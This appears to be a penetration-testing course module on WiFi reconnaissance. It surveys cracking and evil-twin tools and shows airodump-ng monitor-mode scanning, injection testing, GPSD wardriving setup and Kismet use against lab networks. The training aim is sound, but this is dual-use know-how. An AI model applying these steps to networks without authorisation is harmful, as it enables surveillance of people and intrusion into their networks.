<!-- htb-academy-module: 298 -->

# WiFi Security Essentials

---

Since the advent of the [802.11](https://en.wikipedia.org/wiki/IEEE_802.11#History) standard, the use of WiFi for network and internet access has grown significantly due to the convenience it provides. In both corporate and personal environments, users rely on WiFi to access online services and perform daily tasks.

However, this widespread reliance has introduced serious security concerns. Wireless networks are vulnerable to a variety of attacks that can compromise user privacy, and in organizational settings, lead to financial loss or reputational damage. Despite this, many companies still lack proper safeguards to secure their wireless infrastructure.

In the sections ahead, we'll explore several common WiFi threats and the tools used to identify and exploit them.

| **Threat** | **Description** |
|-----------|------------------|
| `Eavesdropping and packet sniffing` | Attackers intercepting unencrypted data in transit. Often occurs through man-in-the-middle attacks or fake captive portals. |
| `Rogue access points and Evil Twins` | Unauthorized or deceptive WiFi hotspots designed to lure users. |
| `Weak encryption standards (WEP, WPA)` | Outdated protocols with known flaws; modern networks should use WPA2 or WPA3. |
| `Bruteforce and dictionary attacks` | Attempts to guess WiFi passwords by exploiting captured handshakes or using wordlists. |
| `WPS vulnerabilities` | Security flaws in the Wi-Fi Protected Setup feature that can be exploited to retrieve credentials. |


In order to assess and exploit these weaknesses, pentesters must use specialized tools tailored to different phases of a wireless engagement. Below is a categorized overview of the tools we'll be covering throughout this module.

---

#### Reconnaissance Tools

These tools are essential during the initial phase of testing. They help identify nearby networks, capture packet data, and analyze wireless traffic.

| **Tool** | **Description** |
|---------|------------------|
| [Airodump-ng](https://www.aircrack-ng.org/doku.php?id=airodump-ng) | Part of the Aircrack-ng suite, used for packet capturing and wireless monitoring. |
| [Kismet](https://www.kismetwireless.net/) | A network detector, packet sniffer, and intrusion detection system. |
| [Sparrow-WiFi](https://github.com/ghostop14/sparrow-wifi) | A graphical WiFi analyzer for Linux that provides real-time visibility into wireless networks. |
| [wifi_db](https://github.com/r4ulcl/wifi_db) | Parses Aircrack-ng captures into a SQLite database for deeper analysis. |
| [LinSSID](https://github.com/chunmeng/linssid-ex) | A graphical WiFi scanner similar to NetStumbler, built for Linux. |
| [WiGLE](https://wigle.net/) | A global database of geolocated WiFi networks submitted by wardrivers. |

---

#### Password Cracking and Brute Force Tools

These tools are used to exploit cryptographic weaknesses based on data captured during reconnaissance.

|**Tool**|**Description**|
|---|---|
| [Air-hammer](https://github.com/Wh1t3Rh1n0/air-hammer)  | An automated WPA/WPA2 PSK attack tool. |
| [Reaver](https://github.com/t6x/reaver-wps-fork-t6x) | Designed for brute force attack against WPS registrar PINs and recover WPA/WPA2 passphrases. |
| [WifiBF](https://github.com/Squuv/WifiBF) | A tool for brute-forcing WiFi passwords. |
| [Wacker](https://github.com/blunderbuss-wctf/wacker) | A collection of scripts used to perform online dictionary attacks on WPA3 access points. |
| [pyrit](https://github.com/JPaulMora/Pyrit) | Allows you to attack wireless networks using pre-computed hashes. |
| [Aircrack-ng](https://www.aircrack-ng.org/) | A complete suite for breaking WiFi network security. |
| [Cowpatty](https://github.com/joswr1ght/cowpatty) | Used to verify captured handshakes and brute-force WiFi passwords. Also capable of using a precomputed hash file (rainbow table). |
| [pmkidcracker](https://github.com/n0mi1k/pmkidcracker) | Targets PMKID features of WPA2 for cracking passwords. |

---

#### Automated Attack Tools

These tools require minimal manual configuration and automate various steps to exploit weak or misconfigured WiFi networks.

| **Tool** | **Description** |
|---------|------------------|
| [Fern Wi-Fi Cracker](https://github.com/savio-code/fern-wifi-cracker) | A GUI-based tool for auditing and recovering WEP/WPA keys. |
| [h4rpy](https://github.com/MS-WEB-BN/h4rpy) | Automates WPA/WPA2 handshake capture and dictionary attacks. |
| [Wifite2](https://github.com/derv82/wifite2) | A Python-based tool for automating wireless auditing tasks. |

---

#### Automated Evil Twin & MitM Attack Tools

These tools are used to simulate rogue access points and perform man-in-the-middle attacks on wireless clients.

| **Tool** | **Description** |
|---------|------------------|
| [EAPHammer](https://github.com/s0lst1c3/eaphammer) | Targets WPA-Enterprise networks with Evil Twin and credential harvesting attacks. |
| [Airgeddon](https://github.com/v1s1t0r1sh3r3/airgeddon) | A multi-purpose wireless attack framework supporting Evil Twin attacks, DoS, and more. |
| [Wirespy](https://academy.hackthebox.com/module/298/section/3437) | A tool designed for network-level spying and MitM attacks. |
| [WifiPumpkin3](https://github.com/P0cL4bs/wifipumpkin3) | A rogue AP framework that supports phishing, DNS spoofing, and traffic manipulation. |
| [Ettercap](https://github.com/Ettercap/ettercap) | A classic network sniffer and man-in-the-middle attack tool. |
| [Bettercap](https://github.com/bettercap/bettercap) | A powerful, modular network attack and monitoring tool with support for wireless attacks. |


---

## Moving On

Now that we've covered the tool landscape at a high level, we'll shift our focus to the `reconnaissance` phase in more detail. In the next sections, we'll explore how tools like `Airodump-ng` and others are used to identify wireless networks, capture data, and build situational awareness before launching attacks.


# Airodump-ng

`Reconnaissance` is the first phase of Wi-Fi penetration testing and arguably the most critical. The goal during this phase is to gather as much information as possible about wireless networks and nearby client devices. This information will guide your decisions throughout the rest of the engagement.

During reconnaissance, we aim to identify the following:

- The SSID and BSSID of all available networks, both broadcast and hidden.
- Each access point's channel and frequency, to determine where networks are operating and to avoid interference.
- The encryption type and authentication method used (e.g., WEP, WPA, WPA2, WPA3).
- Signal strength (RSSI), which helps estimate proximity and viable attack range.
- Channel utilization, which reveals spectrum congestion and may influence attack timing.
- Connected clients, which can expose additional vulnerabilities or potential pivot points.

These details help us build a clear picture of the wireless environment, pinpoint viable targets, and determine which tools and techniques are most appropriate during later phases. This is where [airodump-ng](https://www.aircrack-ng.org/doku.php?id=airodump-ng) comes in. As a foundational tool for Wi-Fi reconnaissance, it allows us to passively gather detailed information about nearby networks and clients with minimal footprint.

---

## Wi-Fi Reconnaissance with Airodump-ng 

`Airodump-ng` is a core tool in the [aircrack-ng suite](https://www.aircrack-ng.org/). Designed to capture raw 802.11 frames and provide visibility into nearby access points and clients, its key capabilities include:

| **Feature**            | **Description**                                                                 |
|---------------------------|---------------------------------------------------------------------------------|
| `Live traffic capture`    | Gathers real-time data about APs and clients from wireless traffic.             |
| `Access point discovery`  | Displays BSSID, SSID, channel, frequency, encryption, and signal strength.      |
| `Client tracking`         | Identifies client MACs and their associated access points.                      |
| `Optional GPS logging`    | Works with GPSD to log the physical location of detected networks.              |
| `Handshake capture`       | Captures authentication handshakes for offline password cracking or analysis.   |

In order to use airodump-ng, we must have a wireless network adapter that supports `monitor mode`.

#### Enabling Monitor Mode with Airodump-ng

Before running an Airodump-ng scan, we need at least one wireless interface with [monitor mode](https://wiki.wireshark.org/CaptureSetup/WLAN#monitor-mode) enabled. Otherwise, we won't be able to passively capture 802.11 frames. 

For instance, let's say our attack host revealed the following network interface.

```shell
ifconfig

<SNIP>

wlan0: flags=4099<UP,BROADCAST,MULTICAST>  mtu 1500
        ether 86:8c:57:24:db:bd  txqueuelen 1000  (Ethernet)
        RX packets 0  bytes 0 (0.0 B)
        RX errors 0  dropped 0  overruns 0  frame 0
        TX packets 0  bytes 0 (0.0 B)
        TX errors 0  dropped 0 overruns 0  carrier 0  collisions 0
```

Most systems label the wireless interface as `wlan0` when it is in managed mode, although this can vary. We should make a note of the name, so that the next steps go smoothly.

To see a brief list of our wireless interfaces and their respective chipsets/drivers/versions, we can run [airmon-ng](https://www.aircrack-ng.org/doku.php?id=airmon-ng).

```shell
sudo airmon-ng

PHY	Interface	Driver		Chipset

phy1	wlan0mon	mac80211_hwsim	HTB Chipset of 802.11 radio(s) for mac80211
phy2	wlan1		mac80211_hwsim	HTB Chipset of 802.11 radio(s) for mac80211
phy6	wlan2		mac80211_hwsim	HTB Chipset of 802.11 radio(s) for mac80211
```

Each chipset supports different 802.11 communications. For example, if our chipset supports 802.11a, we'll likely be able to scan 5 GHz wireless networks. 

Now, to put our interface into monitor mode, we can run `airmon-ng` with the `start` argument followed by the interface name.

```shell
sudo airmon-ng start wlan0

Found 4 processes that could cause trouble.
Kill them using 'airmon-ng check kill' before putting
the card in monitor mode, they will interfere by changing channels
and sometimes putting the interface back in managed mode

    PID Name
    178 avahi-daemon
    192 wpa_supplicant
    197 avahi-daemon
    206 NetworkManager

PHY	Interface	Driver		Chipset

phy1	wlan0		mac80211_hwsim	HTB Chipset of 802.11 radio(s) for mac80211
		(mac80211 monitor mode vif enabled for [phy1]wlan0 on [phy1]wlan0mon)
		(mac80211 station mode vif disabled for [phy1]wlan0)
```

After the transition, the interface name often changes to something like `wlan0mon`.

Conversely, to disable monitor mode, we can use the `stop` keyword. 

```shell
sudo airmon-ng stop wlan0mon

PHY	Interface	Driver		Chipset

phy1	wlan0mon	mac80211_hwsim	HTB Chipset of 802.11 radio(s) for mac80211
		(mac80211 station mode vif enabled on [phy1]wlan0)
		(mac80211 monitor mode vif disabled for [phy1]wlan0mon)
phy2	wlan1		mac80211_hwsim	HTB Chipset of 802.11 radio(s) for mac80211
phy6	wlan2		mac80211_hwsim	HTB Chipset of 802.11 radio(s) for mac80211
```

Occasionally, it may be necessary run the `check kill` keywords. This will terminate any processes that might interfere with our scanning.

```shell
sudo airmon-ng check kill
```

To double-check if our interface is in monitor mode, we can use `iwconfig`.

```shell
iwconfig

lo        no wireless extensions.

eth0      no wireless extensions.

wlan0mon  IEEE 802.11  Mode:Monitor  Frequency:2.457 GHz  Tx-Power=30 dBm   
          Retry short  long limit:2   RTS thr:off   Fragment thr:off
          Power Management:off
```

We can also enable monitor mode without Airmon-ng.

#### Enabling Monitor Mode with IW

First, we will bring the interface down,

```shell
sudo ifconfig wlan0 down
```

Next, we use the [iw](https://linux.die.net/man/8/iw) utility to set `wlan0` to monitor mode.

```shell
sudo iw dev wlan0 set monitor none
```

After making the change, we bring 

```shell
sudo ifconfig wlan0 up
```

When it comes time to switch back to managed mode, we can run the following:

```shell
sudo iw dev wlan0 set type managed
```

## Testing Packet Injection Capabilities

Once our card is in monitor mode, we need to verify that it can perform packet injection. To do this, we can use [aireplay-ng](https://www.aircrack-ng.org/doku.php?id=aireplay-ng) in `test` mode.

```shell
sudo aireplay-ng --test wlan0mon

13:04:13  Trying broadcast probe requests...
13:04:13  Injection is working!
13:04:15  Found 3 APs

13:04:15  Trying directed probe requests...
13:04:15  52:DC:8C:79:EB:87 - channel: 1 - 'PulseGrid'
13:04:15  Ping (min/avg/max): 0.165ms/0.824ms/2.792ms Power: -29.00
13:04:15  30/30: 100%

13:04:15  D8:D3:2D:EB:29:D6 - channel: 1 - 'PulseGrid-INT'
13:04:15  Ping (min/avg/max): 0.391ms/3.181ms/32.727ms Power: -29.00
13:04:15  30/30: 100%

13:04:15  3E:91:31:2D:6E:80 - channel: 1 - 'PulseGrid-ENT'
13:04:15  Ping (min/avg/max): 0.281ms/1.440ms/7.410ms Power: -29.00
13:04:15  30/30: 100%
```

The output above confirms successful packet injection. To test injection on a specific channel (especially in the `5 GHz` range), we must first set our wireless adapter to that channel.


```shell
sudo iw dev wlan0 set channel 1
```

Then, we can execute `aireplay-ng` `--test` command once again.


<div class="alert alert-primary fade show" role="alert">
  <i class="mdi mdi-information-outline mr-2"></i> <b>Note:</b> Some wireless adapters support monitor mode on 5 GHz but fail to inject packets on those channels. Always validate both monitor mode and injection separately when working in 5 GHz bands.
</div>
<br>

---

## Scanning with Airodump-ng

Once we've confirmed that our wireless interface supports both monitor mode and packet injection, we can begin scanning for wireless networks.

```shell
sudo airodump-ng wlan0mon

 CH  9 ][ Elapsed: 6 s ][ 2025-02-21 13:07 

 BSSID              PWR  Beacons    #Data, #/s  CH   MB   ENC CIPHER  AUTH ESSID

 52:DC:8C:79:EB:87  -28        8        2    0   1   54   WPA3 CCMP   SAE  PulseGrid                                                                                 
 3E:91:31:2D:6E:80  -28        8        0    0   1   54   WPA2 CCMP   MGT  PulseGrid-ENT                                                                             
 D8:D3:2D:EB:29:D6  -28        8        2    0   1   54   WPA2 CCMP   PSK  PulseGrid-INT                                                                             

 BSSID              STATION            PWR   Rate    Lost    Frames  Notes  Probes

 (not associated)   1A:9A:D3:7B:9E:9E  -49    0 - 1      0        2         PulseGrid-INT                                                                             
 (not associated)   96:EF:52:B1:39:5B  -49    0 - 1      5        2                                                                                                   
 52:DC:8C:79:EB:87  06:24:4F:EE:8C:B0  -29    0 - 1     19        3         PulseGrid                                                                                 
 D8:D3:2D:EB:29:D6  6A:44:3C:66:54:C7  -29    0 -54      0        1
```

Running `airodump-ng` without any flags will scan all channels and display all detected networks and clients. While this provides a broad overview, it can result in a large amount of data. To make our scans more focused, we can apply filters such as BSSID and channel.

For example, if our target network is `PulseGrid-INT`, its BSSID is `D8:D3:2D:EB:29:D6`, and it operates on channel `1`, we can use the following command:


```shell
sudo airodump-ng --bssid D8:D3:2D:EB:29:D6 -c 1 wlan0mon

 CH  1 ][ Elapsed: 6 s ][ 2025-02-21 13:07 

 BSSID              PWR RXQ  Beacons    #Data, #/s  CH   MB   ENC CIPHER  AUTH ESSID

 D8:D3:2D:EB:29:D6  -28 100       75        2    0   1   54   WPA2 CCMP   PSK  PulseGrid-INT                                                                         

 BSSID              STATION            PWR   Rate    Lost    Frames  Notes  Probes

 D8:D3:2D:EB:29:D6  6A:44:3C:66:54:C7  -29    0 -36      0        2         PulseGrid-INT    
```

Refining our scan helps eliminate unnecessary noise and presents clearer, more relevant data. The lower section of the output shows client devices (both associated and unassociated), their signal strength, and activity. For additional details like the manufacturer of an access point, or to see whether WPS is enabled, we can include the `--wps` and `--manufacturer` flags.

```shell
sudo airodump-ng --bssid D8:D3:2D:EB:29:D6 -c 1 --wps --manufacturer wlan0mon

 CH  1 ][ Elapsed: 0 s ][ 2025-02-21 20:18 

 BSSID              PWR RXQ  Beacons    #Data, #/s  CH   MB   ENC CIPHER  AUTH WPS    ESSI          MANUFACTURER

 D8:D3:2D:EB:29:D6  -28   0       18        0    0   1   54   WPA2 CCMP   PSK  0.0    PulseGrid-INT Unknown                                                                                                                                                                              

 BSSID              STATION            PWR   Rate    Lost    Frames  Notes  Probes
```

The `--manufacturer` flag performs an OUI lookup on the BSSID to identify the vendor. Keep in mind that some devices use randomized MAC addresses, which can interfere with this kind of fingerprinting.

If you'd like to learn more about the meaning of the fields displayed by Airodump-ng, refer to the official documentation [here](https://www.aircrack-ng.org/doku.php?id=airodump-ng#what_s_the_meaning_of_the_fields_displayed_by_airodump-ng).

## Moving On

Airodump-ng is a fundamental tool in Wi-Fi penetration testing. However, it is not indispensable. Alternative tools exist that offer comparable functionality and, in some cases, present the data in more accessible or visually intuitive formats. We will showcase several of these in the upcoming sections/

---


# GPSD

--- 

In order to use tools that support GPS-based network mapping, we need to configure [GPSD](https://gpsd.gitlab.io/gpsd/index.html), the GPS daemon responsible for handling GPS data on Linux systems. 

Let's say we're working in a large area or trying to determine the precise physical location of a wireless network. In this scenario, the ability to combine wireless scanning with geographic positioning (also known as `wardriving`) would benefit us tremendously. A typical wardriving setup includes at least one wireless interface capable of monitor mode and packet injection, along with a GPS source to track position.

![Laptop connected to a wireless interface and a GPS interface.](images/module-298-001.png)

Most commonly, GPS data is collected using USB GPS receivers that are compatible with GPSD, but there are other options, such as Bluetooth GPS modules or devices with integrated [GNSS](https://en.wikipedia.org/wiki/GNSS_applications) chipsets. Once configured, GPSD provides valuable telemetry such as:

- `Latitude and Longitude`
- `Signal Strength`
- `802.11 Beacon Frames`

This location data can then be fed into reconnaissance tools for live positioning, data logging, and wireless network mapping.

---

## Using a Physical USB Interface

If you're using a physical USB GPS receiver, the first step is to install the required packages.

```shell
sudo apt install gpsd gpsd-clients libgps-dev libgps 
```

Once installed, we can check the status of `gpsd` and confirm whether the system has detected the GPS device.

```shell
systemctl | grep gpsd

  gpsd.service                                                                             loaded active running   GPS (Global Positioning System) Daemon
  gpsdctl@ttyUSB0.service                                                                  loaded active exited    Manage ttyUSB0 for GPS daemon
  system-gpsdctl.slice                                                                     loaded active active    system-gpsdctl.slice
  gpsd.socket 
```

What we're looking for here is the device name. For most USB GPS dongles, it will appear as something like `ttyUSB0`. If the device isn't showing up properly or is bound to the wrong interface, we can stop the current service and manually start GPSD using the correct device name.

```shell
sudo systemctl stop gpsd
sudo systemctl stop gpsd.socket
sudo systemctl stop system-gpsdctl.slice
sudo gpsd /dev/ttyUSB0
```

After restarting with the correct interface, we can test whether GPSD is receiving data by launching `gpsmon`. 

```shell
gpsmon

tcp://localhost:2947          NMEA0183>
┌──────────────────────────────────────────────────────────────────────────────┐
│Time: 1234-56 Lat: 25.000000' N   Lon: 71.000000' W │ver":"MTK-3301","subtype":
└───────────────────────────────── Cooked TPV ─────────────────────────────────┘
┌──────────────────────────────────────────────────────────────────────────────┐
│ GPGSA GPRMC GPZDA GPGGA GPGSV                                                │
└───────────────────────────────── Sentences ──────────────────────────────────┘
┌───────────────────────┌─────────────────────────┌────────────────────────────┐
│ SVID  PRN  Az El SN HU│Time:     123456.000     │Time:      123456.000       │
│GP xx   xx xxx xx xx  Y│Latitude:    xxxx.xxxx N │Latitude:  xxxx.xxxx        │
│GP xx   xx xxx xx xx  Y│Longitude:  xxxxx.xxxx W │Longitude: xxxxx.xxxx       │
│GP xx   xx xxx xx xx  Y│Speed:    0.00           │Altitude:  xxx.x            │
│GP xx   xx xxx xx xx  Y│Course:   xxx.xx         │Quality:   1   Sats:  5     │
│GP xx   xx xxx xx xx  Y│Status:   A        FAA:A │HDOP:      x.xx             │
│GP xx   xx xxx xx xx  N│MagVar:                  │Geoid:     -xx.x            │
│GP xx   xx xxx xx xx  N└───────── RMC ───────────└─────────── GGA ────────────┘
│GP xx   xx xxx xx xx  N┌─────────────────────────┌────────────────────────────┐
│GP xx   xx xxx xx xx  N│Mode: xx Sats: x x xx +  │UTC:           RMS:         │
│GP xx   xx xxx xx xx  N│DOP H=x.xx V=x.xx P=x.xx │MAJ:           MIN:         │
│GP xx   xx xxx xx xx  N│TOFF:  0.xxxxxxxxx       │ORI:           LAT:         │
│GP xx   xx xxx xx xx  N│PPS: N/A                 │LON:           ALT:         │
└──────── GSV ──────────└────── GSA + PPS ────────└─────────── GST ────────────┘
(35) $GPZDA,xxxxxx.xxx,xx,xx,xxxx,,*xA
(74) $GPGGA,xxxxxx.xxx,xxxx.xxxx,N,xxxxx.xxxx,W,x,x,x.xx,xxx.x,M,-xx.x,M,,*xx
(52) $GPGSA,x,x,xx,xx,xx,xx,xx,,,,,,,,x.xx,x.xx,0.xx*xF
```

[GPSMon](https://gpsd.gitlab.io/gpsd/gpsmon.html) displays real-time GPS data, including current latitude and longitude, satellite count, speed, course, and more. If data is being displayed, it confirms that the GPS daemon is running properly and that the receiver is actively collecting location information.

---

## Simulating a Physical USB Interface

If you don't have access to a physical GPS receiver, it's still possible to simulate one using virtual serial ports and manually generated GPS data. This can be fantastic for testing, training, or lab setups. Start by installing the required GPS and serial tools.

```shell
sudo apt update
sudo apt install gpsd gpsd-clients gpsd-tools
```

We'll use `socat` to create two linked pseudo-terminals. This simulates a GPS device by letting us send fake [GPS sentences](https://en.wikipedia.org/wiki/NMEA_0183) from one terminal to another.

```shell
sudo apt install socat	
socat -d -d pty,raw,echo=0 pty,raw,echo=0

2025/03/10 14:02:22 socat[21256] N PTY is /dev/pts/6
2025/03/10 14:02:22 socat[21256] N PTY is /dev/pts/7
2025/03/10 14:02:23 socat[21256] N starting data transfer loop with FDs [5,5] and [7,7]
```

In this example, `/dev/pts/6` will act as the simulated GPS receiver, and `/dev/pts/7` will be the source of the fake data. Now, restart GPSD and point it to the simulated interface.

```shell
sudo systemctl stop gpsd
sudo systemctl stop gpsd.socket
sudo systemctl stop system-gpsdctl.slice
sudo gpsd /dev/pts/6
```

If needed, we can configure GPSD to use our virtual device by updating the default configuration file.

```shell
sudo sed -i 's|DEVICES="/dev/pts/[0-9]*"|DEVICES="/dev/pts/6"|' /etc/default/gpsd
```

Once set, we can send a single test GPS sentence to the paired virtual port `/dev/pts/7`. 

```shell
echo '$GPRMC,123519,A,4807.038,N,01131.000,E,022.4,084.4,230394,003.1,W*6A' > /dev/pts/7
```

To simulate continuous GPS output, we can create a small Bash script that loops and sends data once per second:

```bash
#!/bin/bash

while true; do
	  echo '$GPRMC,123519,A,4807.038,N,01131.000,E,022.4,084.4,230394,003.1,W*6A' > /dev/pts/8
	  sleep 1
done
```

Save the script (e.g., `data_traffic.sh`) and run it with sudo.

```shell
sudo sh ./data_traffic.sh
```

Now, restart the `gpsd` service to ensure it's properly reading from the virtual device.

```shell
sudo systemctl restart gpsd
```

Finally, we can verify the setup using `gpsmon`, pointing it to the simulated GPS port.

```shell
sudo gpsmon /dev/pts/6

tcp://localhost:2947          NMEA0183>
┌──────────────────────────────────────────────────────────────────────────────┐
│Time: 1234-56 Lat: 25.000000' N   Lon: 71.000000' W │ver":"MTK-3301","subtype":
└───────────────────────────────── Cooked TPV ─────────────────────────────────┘
┌──────────────────────────────────────────────────────────────────────────────┐
│ GPGSA GPRMC GPZDA GPGGA GPGSV                                                │
└───────────────────────────────── Sentences ──────────────────────────────────┘
┌───────────────────────┌─────────────────────────┌────────────────────────────┐
│ SVID  PRN  Az El SN HU│Time:     123456.000     │Time:      123456.000       │
│GP xx   xx xxx xx xx  Y│Latitude:    xxxx.xxxx N │Latitude:  xxxx.xxxx        │
│GP xx   xx xxx xx xx  Y│Longitude:  xxxxx.xxxx W │Longitude: xxxxx.xxxx       │
│GP xx   xx xxx xx xx  Y│Speed:    0.00           │Altitude:  xxx.x            │
│GP xx   xx xxx xx xx  Y│Course:   xxx.xx         │Quality:   1   Sats:  5     │
│GP xx   xx xxx xx xx  Y│Status:   A        FAA:A │HDOP:      x.xx             │
│GP xx   xx xxx xx xx  N│MagVar:                  │Geoid:     -xx.x            │
│GP xx   xx xxx xx xx  N└───────── RMC ───────────└─────────── GGA ────────────┘
│GP xx   xx xxx xx xx  N┌─────────────────────────┌────────────────────────────┐
│GP xx   xx xxx xx xx  N│Mode: xx Sats: x x xx +  │UTC:           RMS:         │
│GP xx   xx xxx xx xx  N│DOP H=x.xx V=x.xx P=x.xx │MAJ:           MIN:         │
│GP xx   xx xxx xx xx  N│TOFF:  0.xxxxxxxxx       │ORI:           LAT:         │
│GP xx   xx xxx xx xx  N│PPS: N/A                 │LON:           ALT:         │
└──────── GSV ──────────└────── GSA + PPS ────────└─────────── GST ────────────┘
(35) $GPZDA,xxxxxx.xxx,xx,xx,xxxx,,*xA
(74) $GPGGA,xxxxxx.xxx,xxxx.xxxx,N,xxxxx.xxxx,W,x,x,x.xx,xxx.x,M,-xx.x,M,,*xx
(52) $GPGSA,x,x,xx,xx,xx,xx,xx,,,,,,,,x.xx,x.xx,0.xx*xF
```

If you see live GPS values updating in real time, your simulated environment is functioning correctly.

## Moving On

With GPSD now configured and supplying location data, we're ready to move on to `Kismet`, a wireless reconnaissance tool that supports GPS integration for mapping and analysis.

---


# Kismet WebUI

---

[Kismet](https://github.com/kismetwireless/kismet) is a multi-platform wireless monitoring tool used for packet sniffing, network discovery, intrusion detection, and wardriving. It works almost entirely passively, meaning it detects access points and clients without sending any packets, making it ideal for stealthy reconnaissance. Kismet supports a wide range of wireless standards (`802.11a/b/g/n/ac/ax`) and interfaces that allow raw monitoring mode. It can also log captured traffic in formats compatible with tools like Wireshark, and includes features for detecting misconfigured devices, probe requests, and wireless attacks. 

Additional features include:

- [An integrated webserver](https://www.kismetwireless.net/docs/readme/configuring/webserver/) with [REST API](https://www.kismetwireless.net/docs/api/)
- [Wardrive Mode with Wigle-compatible log files](https://www.kismetwireless.net/docs/readme/configuring/wardrive/)
- [Custom plugin support](https://www.kismetwireless.net/docs/dev/plugins/) 
- [Configurable wireless intrusion detection system (WIDS) with syslog and SIEM integration](https://www.kismetwireless.net/docs/readme/alerts/alerts/)
- [Packet streaming from remote capture nodes](https://www.kismetwireless.net/docs/readme/remotecap/remotecap/)

Kismet is made up of two main components: a real-time web-based UI (`Kismet WebUI`) for live monitoring and management of wireless data, and a set of command-line `kismetdb tools` for offline analysis and conversion of captured logs. 

---

## Setting Up Kismet

To install Kismet, use your package manager.

```shell
sudo apt-get install kismet
```

If you're using a GPS USB device for geolocation, GPSD will need to be configured.

```shell
sudo gpsd -n -N -D 2 /dev/ttyUSB0
```

To verify that the GPS device is functioning, we can use the `cgps` utility.

```shell
cgps -s
```

Next, we need to configure Kismet to connect to the GPS service. Open the file `/etc/kismet/kismet.conf` and locate the GPS section.

```kismet.conf
# gps=serial:device=/dev/ttyACM0,name=laptop
# gps=tcp:host=1.2.3.4,port=4352
# gps=gpsd:host=localhost,port=2947
# gps=virtual:lat=123.45,lon=45.678,alt=1234
# gps=web:name=gpsweb
```

Then, update it to use GPSD with reconnection support.

```kismet.conf
# gps=serial:device=/dev/ttyACM0,name=laptop
# gps=tcp:host=1.2.3.4,port=4352
gps=gpsd:host=localhost,port=2947,reconnect=true
# gps=virtual:lat=123.45,lon=45.678,alt=1234
# gps=web:name=gpsweb
```

The `reconnect=true` option ensures Kismet will automatically re-establish the GPS connection if it's interrupted. With GPS configured, the next step is to prepare our wireless interface by switching it to monitor mode. 

Start by identifying the interface name.

```shell
ifconfig

<SNIP>
wlan0: flags=4099<UP,BROADCAST,MULTICAST>  mtu 1500
        ether 42:00:00:00:01:00  txqueuelen 1000  (Ethernet)
        RX packets 0  bytes 0 (0.0 B)
        RX errors 0  dropped 0  overruns 0  frame 0
        TX packets 0  bytes 0 (0.0 B)
        TX errors 0  dropped 0 overruns 0  carrier 0  collisions 0
```

Then use `airmon-ng` to enable monitor mode. 


```shell
sudo airmon-ng start wlan0

PHY	Interface	Driver		Chipset

phy1	wlan0		mac80211_hwsim	HTB Chipset of 802.11 radio(s) for mac80211
		(mac80211 monitor mode vif enabled for [phy1]wlan0 on [phy1]wlan0mon)
		(mac80211 station mode vif disabled for [phy1]wlan0)
phy2	wlan1		mac80211_hwsim	HTB Chipset of 802.11 radio(s) for mac80211
phy6	wlan2		mac80211_hwsim	HTB Chipset of 802.11 radio(s) for mac80211

```

This will create a new interface, typically named `wlan0mon`, which Kismet will use for capturing packets.

Now, we can start Kismet.

```shell
sudo kismet -c wlan0mon
```

---

## Reconnaissance with Kismet

To access the Kismet WebUI, navigate to `localhost:2501` in your browser and set up the login credentials. These credentials will be required each time we launch Kismet.

![Kismet setup dialog prompting for a login with username, password, and confirm fields, and a Save button. Instructions mention storing the login in a config file.](images/module-298-009.png)

Once logged in, the overview screen displays discovered networks and client devices.

![Kismet interface showing a table of detected Wi-Fi devices with details like name, type, encryption, signal, channel, and data, plus a log of detection messages below.](images/module-298-008.png)

The interface includes:

- A navigation sidebar for switching views
- GPS coordinates and status (top-right corner)
- A list of devices with metadata such as MAC address, device type, encryption, and signal strength
- A message log showing real-time events such as new devices or alerts

Among the discovered devices, some are access points (`Wi-Fi AP`), and some are clients (other devices connected or trying to connect). We can click on a device to see more detailed information.

![Device info panel for NetZone-0 Wi-Fi AP, showing MAC address, manufacturer, channel 1, main frequency 2.412 GHz, signal strength, and a bar chart of packet frequency distribution.](images/module-298-007.png)

The `Device Info` window displays key details such as the device's MAC address, manufacturer, SSID, signal strength, and the timestamps for when it was first and last seen. A graph is also shown, visualizing the packet frequency distribution for the device's primary operating channel. 

Scrolling further, we can examine signal metrics and encryption status.

![Device info for NetZone-0 showing signal strength, packet statistics with donut charts for packet types and direction, and zero data packets or errors.](images/module-298-006.png)

This section shows real-time signal strength readings, including the most recent, minimum, and maximum values—all recorded here at `-30 dBm`. It also displays the distribution of captured packets and whether the traffic was encrypted. 

Another useful tab is `Wi-Fi (802.11)`.

![Wi-Fi info for NetZone-0 showing uptime, MAC address, beacon fingerprint, 55,990 management packets, zero data packets, and advertised SSID NetZone-0.](images/module-298-005.png)

The `Wi-Fi (802.11)` tab presents additional information such as the last beaconed SSID, the BSSID, and how long the device has been active. It includes a breakdown of packet types and counts (e.g., 55,990 packets captured), as well as retransmissions, errors, or fragmentation. The `Last Probed SSID` field shows the network that the device last attempted to connect to. 

Scrolling down reveals further broadcast and response characteristics.

![Wi-Fi details for NetZone-0 showing WPA2 encryption, AES-CCM, beacon and max rates, first and last seen times, location coordinates, and one associated client.](images/module-298-004.png)

Here, we see the SSID (`NetZone-0`), encryption details (`WPA2 WPA2-PSK AES-CCM`), and a note that Management Frame Protection (MFP) is unavailable. MFP helps defend against spoofing and disassociation attacks by protecting Wi-Fi management frames. This section also includes timing data for when the SSID was first and last observed, the beacon transmission rate (`10/sec`), and the maximum data rate (`54 MBit/s`). Below this, you'll find information about connected clients and their recorded GPS locations. 

Switching to the `Alerts` tab, we can review logged security-related events.

![Kismet alerts table showing repeated low-severity spoofing alerts of type NOCLIENTMFP, with details for time, transmitter, source, and destination.](images/module-298-003.png)

In this example, the alert log contains several entries for spoofing attempts, each marked with a low severity rating. These logs help identify suspicious activity or policy violations on the network. 

At the bottom of the interface, the `Channels` tab provides a visual breakdown of activity across Wi-Fi channels.

![Bar chart showing active devices per channel: 3 at 2.412 GHz, 2 at 2.457 GHz, and 1 at 2.462 GHz.](images/module-298-002.png)

This chart shows how many devices are active on each 2.4 GHz channel, helping you identify crowded frequencies or spot underutilized ones for focused scanning.

---

## Additional Settings

If we already have reconnaissance data about our target network, we can configure Kismet to focus more narrowly and reduce unnecessary noise. One way to do this is by disabling channel hopping.

To begin, open the `/etc/kismet/kismet.conf` file and locate the following lines:

```kismet.conf (Original)
# Hop channels if possible
channel_hop=true

# How fast do we hop channels?  Time can be hops/second or hops/minute.
channel_hop_speed=5/sec
```

Update the settings as shown below to disable hopping and lock Kismet to a single channel.

```kismet.conf (Modified)
# Hop channels if possible
channel_hop=false

# How fast do we hop channels?  Time can be hops/second or hops/minute.
channel_hop_speed=5/sec
```

Once that's done, we can manually set the wireless interface to a specific channel (e.g., channel 5) with the following command:

```shell
sudo iw dev wlan0 set channel 5
```

